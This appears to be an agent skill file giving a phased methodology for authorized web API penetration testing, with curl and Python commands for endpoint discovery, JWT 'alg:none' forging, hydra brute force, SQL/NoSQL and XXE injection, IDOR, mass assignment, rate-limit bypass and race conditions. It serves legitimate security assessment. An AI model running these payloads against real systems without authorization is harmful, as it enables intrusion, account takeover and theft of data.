---
name: web-api-security-testing-methodology
description: >
  Structured methodology for REST/GraphQL/gRPC API testing: endpoint discovery,
  authentication testing, authorization testing, input validation, rate limiting,
  business logic. Use when planning systematic web API security assessments.
---

# Web API Security Testing Methodology

## Purpose

Provide a structured, repeatable methodology for security testing of web APIs
across REST, GraphQL, and gRPC paradigms. This skill guides testers through
systematic endpoint discovery, authentication and authorization validation,
input handling analysis, and business logic testing with practical commands
and tool references.

## Prerequisites

- Written authorization for the target API environment
- API documentation (OpenAPI/Swagger, GraphQL schema, or protobuf definitions) if available
- Web proxy (Burp Suite, Caido, or ZAP) configured for API traffic
- Postman or Insomnia for structured request building
- cURL, httpie, or grpcurl installed
- Python 3.x with requests library
- Valid API credentials for at least two privilege levels
- jq for JSON response parsing

## Core Workflow

### Phase 1 — API Discovery and Fingerprinting

Identify all exposed API endpoints and their technology stack.

```bash
# Discover OpenAPI/Swagger documentation endpoints
for path in /swagger.json /openapi.json /api-docs /swagger-ui.html \
  /v1/swagger.json /v2/api-docs /docs /redoc; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" https://target.example$path)
  echo "$CODE $path"
done

# Discover GraphQL endpoints
for path in /graphql /graphiql /v1/graphql /api/graphql /gql /query; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    -H "Content-Type: application/json" \
    -d '{"query":"{__typename}"}' https://target.example$path)
  echo "$CODE $path"
done

# Enumerate REST endpoints via wordlist
ffuf -u https://target.example/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -mc 200,201,301,302,401,403,405 -o api-endpoints.json

# Probe HTTP methods on discovered endpoints
for endpoint in /api/users /api/orders /api/admin; do
  for method in GET POST PUT PATCH DELETE OPTIONS HEAD; do
    CODE=$(curl -s -o /dev/null -w "%{http_code}" -X $method https://target.example$endpoint)
    echo "$method $endpoint: $CODE"
  done
done

# Use httpx for bulk probing
echo "https://target.example" | httpx -paths /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -mc 200,201,301,401,403 -silent
```

### Phase 2 — Authentication Testing

Verify authentication mechanisms are properly implemented.

```bash
# Test unauthenticated access to protected endpoints
curl -s https://target.example/api/users/me | jq .

# Test with expired/invalid tokens
curl -s -H "Authorization: Bearer invalid.token.here" \
  https://target.example/api/users/me | jq .

# Test API key locations: header, query param, cookie
curl -s -H "X-API-Key: test" https://target.example/api/data | jq .
curl -s "https://target.example/api/data?api_key=test" | jq .

# Test JWT algorithm none attack
python3 -c "
import base64, json
header = base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).rstrip(b'=')
payload = base64.urlsafe_b64encode(json.dumps({'sub':'admin','role':'admin'}).encode()).rstrip(b'=')
print(f'{header.decode()}.{payload.decode()}.')
"

# Test basic auth brute force (with authorization)
hydra -l admin -P /usr/share/seclists/Passwords/Common-Credentials/top-1000.txt \
  target.example https-get /api/admin -f -t 4

# Verify token expiration enforcement
# Get a token, wait for expiry, attempt reuse
TOKEN=$(curl -s -X POST https://target.example/api/auth/login \
  -d '{"username":"test","password":"test"}' | jq -r .token)
echo "Token: $TOKEN"
# After expiry window:
curl -s -H "Authorization: Bearer $TOKEN" https://target.example/api/users/me | jq .
```

### Phase 3 — Authorization and Access Control

Test horizontal and vertical privilege boundaries.

```bash
# Horizontal privilege escalation: Access another user's resources
TOKEN_USER_A="<token_a>"
TOKEN_USER_B="<token_b>"

# Get User A's ID
USER_A_ID=$(curl -s -H "Authorization: Bearer $TOKEN_USER_A" \
  https://target.example/api/users/me | jq -r .id)

# Try User B accessing User A's data
curl -s -H "Authorization: Bearer $TOKEN_USER_B" \
  https://target.example/api/users/$USER_A_ID | jq .

# Vertical privilege escalation: normal user accessing admin endpoints
curl -s -H "Authorization: Bearer $TOKEN_USER_A" \
  https://target.example/api/admin/users | jq .

# Test IDOR across all CRUD operations
for ID in 1 2 3 100 999; do
  curl -s -H "Authorization: Bearer $TOKEN_USER_A" \
    https://target.example/api/orders/$ID | jq '.id, .user_id'
done

# Test parameter-based access control bypass
curl -s -H "Authorization: Bearer $TOKEN_USER_A" \
  -X PUT https://target.example/api/users/$USER_A_ID \
  -H "Content-Type: application/json" \
  -d '{"role":"admin"}' | jq .

# GraphQL authorization testing
curl -s -X POST https://target.example/graphql \
  -H "Authorization: Bearer $TOKEN_USER_A" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ allUsers { id email role } }"}' | jq .
```

### Phase 4 — Input Validation Testing

Test all input vectors for injection and validation weaknesses.

```bash
# SQL injection in API parameters
curl -s "https://target.example/api/users?search=admin'+OR+1=1--" | jq .
curl -s -X POST https://target.example/api/users \
  -H "Content-Type: application/json" \
  -d '{"name":"test","email":"test'\'' OR 1=1--@example.com"}' | jq .

# NoSQL injection
curl -s -X POST https://target.example/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":{"$gt":""},"password":{"$gt":""}}' | jq .

# Mass assignment / parameter pollution
curl -s -X POST https://target.example/api/register \
  -H "Content-Type: application/json" \
  -d '{"username":"newuser","password":"pass123","role":"admin","isAdmin":true}' | jq .

# Content-Type manipulation
curl -s -X POST https://target.example/api/data \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><data>&xxe;</data>'

# GraphQL injection and introspection
curl -s -X POST https://target.example/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{__schema{types{name fields{name type{name}}}}}"}' | jq .

# Test oversized payloads
python3 -c "import json; print(json.dumps({'data': 'A'*1000000}))" | \
  curl -s -X POST https://target.example/api/data \
  -H "Content-Type: application/json" -d @- | jq .
```

### Phase 5 — Rate Limiting and Resource Exhaustion

```bash
# Test rate limiting on authentication endpoint
for i in $(seq 1 100); do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    https://target.example/api/auth/login \
    -H "Content-Type: application/json" \
    -d '{"username":"admin","password":"wrong'$i'"}')
  echo "Attempt $i: $CODE"
  [ "$CODE" = "429" ] && echo "Rate limited at attempt $i" && break
done

# Test rate limiting bypass via header manipulation
for header in "X-Forwarded-For: 127.0.0.$((RANDOM%255))" \
  "X-Real-IP: 10.0.0.$((RANDOM%255))" \
  "X-Originating-IP: 192.168.1.$((RANDOM%255))"; do
  curl -s -o /dev/null -w "%{http_code}" -H "$header" \
    -X POST https://target.example/api/auth/login \
    -d '{"username":"admin","password":"wrong"}' 
done

# GraphQL batch query abuse
curl -s -X POST https://target.example/graphql \
  -H "Content-Type: application/json" \
  -d '[{"query":"{user(id:1){email}}"},{"query":"{user(id:2){email}}"},{"query":"{user(id:3){email}}"}]' | jq .

# Test pagination abuse
curl -s "https://target.example/api/users?page=1&limit=999999" | jq '.| length'
```

### Phase 6 — Business Logic and Data Exposure

```bash
# Test for excessive data exposure
curl -s -H "Authorization: Bearer $TOKEN" \
  https://target.example/api/users/me | jq 'keys'
# Look for: password_hash, internal_id, ssn, credit_card, etc.

# Test negative values in financial operations
curl -s -X POST https://target.example/api/orders \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id":1,"quantity":-5,"price":-100}' | jq .

# Test race conditions with parallel requests
seq 1 10 | xargs -P 10 -I {} curl -s -X POST \
  https://target.example/api/redeem-coupon \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"code":"DISCOUNT50"}' -o /dev/null -w "Request {}: %{http_code}\n"

# Test API versioning bypass
for ver in v1 v2 v3 v0 internal; do
  curl -s -o /dev/null -w "%{http_code} /$ver/users\n" \
    https://target.example/$ver/users
done

# Check for debug/internal endpoints
for path in /api/debug /api/internal /api/health /api/metrics \
  /api/status /api/info /api/env; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" https://target.example$path)
  [ "$CODE" != "404" ] && echo "FOUND $CODE $path"
done
```

### Phase 7 — Documentation and Reporting

Compile findings organized by:

1. **Critical:** Authentication bypass, broken authorization, injection
2. **High:** Mass assignment, excessive data exposure, SSRF
3. **Medium:** Missing rate limiting, verbose errors, CORS misconfiguration
4. **Low:** Missing security headers, information disclosure in headers

For each finding, document:
- Affected endpoint and HTTP method
- Request/response evidence
- Reproduction steps
- OWASP API Top 10 mapping
- Remediation guidance with code examples

## Quick Reference

| Test Area            | Tools                              | Key Technique              |
|----------------------|------------------------------------|----------------------------|
| Endpoint Discovery   | ffuf, httpx, gobuster              | Wordlist-based fuzzing     |
| Authentication       | Burp Suite, hydra, jwt_tool        | Token analysis, brute-force|
| Authorization        | Burp Autorize, curl                | Role-switching IDOR tests  |
| Input Validation     | sqlmap, Burp Scanner, curl         | Injection across vectors   |
| Rate Limiting        | curl loops, Burp Intruder          | Parallel request flooding  |
| Business Logic       | Postman, curl, race-the-web        | Workflow abuse testing     |
| GraphQL              | graphql-voyager, InQL, curl        | Introspection, batching    |
| gRPC                 | grpcurl, grpc-tools                | Reflection, message fuzz   |

## Recommended Tools

| Tool | Purpose | Install |
|------|---------|---------|
| **sqlmap** | Automated SQL injection testing | `apt install sqlmap` |
| **Arjun** | Hidden HTTP parameter discovery | `pip3 install arjun` |
| **kiterunner** | API endpoint brute-forcer | `go install github.com/assetnote/kiterunner/cmd/kr@latest` |
| **GraphQLmap** | GraphQL pentesting engine | `git clone https://github.com/swisskyrepo/GraphQLmap` |
| **InQL** | Burp extension for GraphQL security | Burp BApp Store |
| **clairvoyance** | GraphQL schema extraction | `pip3 install clairvoyance` |
| **jwt_tool** | JWT token manipulation and cracking | `git clone https://github.com/ticarpi/jwt_tool` |
| **Autorize** | Authorization enforcement detection | Burp BApp Store |
| **Turbo Intruder** | Rate limiting and race condition testing | Burp BApp Store |
| **nuclei** | API vulnerability scanning templates | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` |
| **httpx** | HTTP probing and tech detection | `go install github.com/projectdiscovery/httpx/cmd/httpx@latest` |

> See `/skills/00-tools-reference/SKILL.md` for full tool documentation.

## Constraints

- Always obtain written authorization before testing APIs
- Do not exfiltrate real user data — use test accounts only
- Rate limiting tests must stay within rules of engagement limits
- GraphQL depth/complexity testing can cause DoS — use caution
- gRPC testing requires protobuf definitions or reflection access
- Record all API requests and responses for evidence
- Do not modify production data without explicit permission
- Report excessive data exposure findings even if access was authorized
- API keys discovered during testing must be reported, not exploited externally
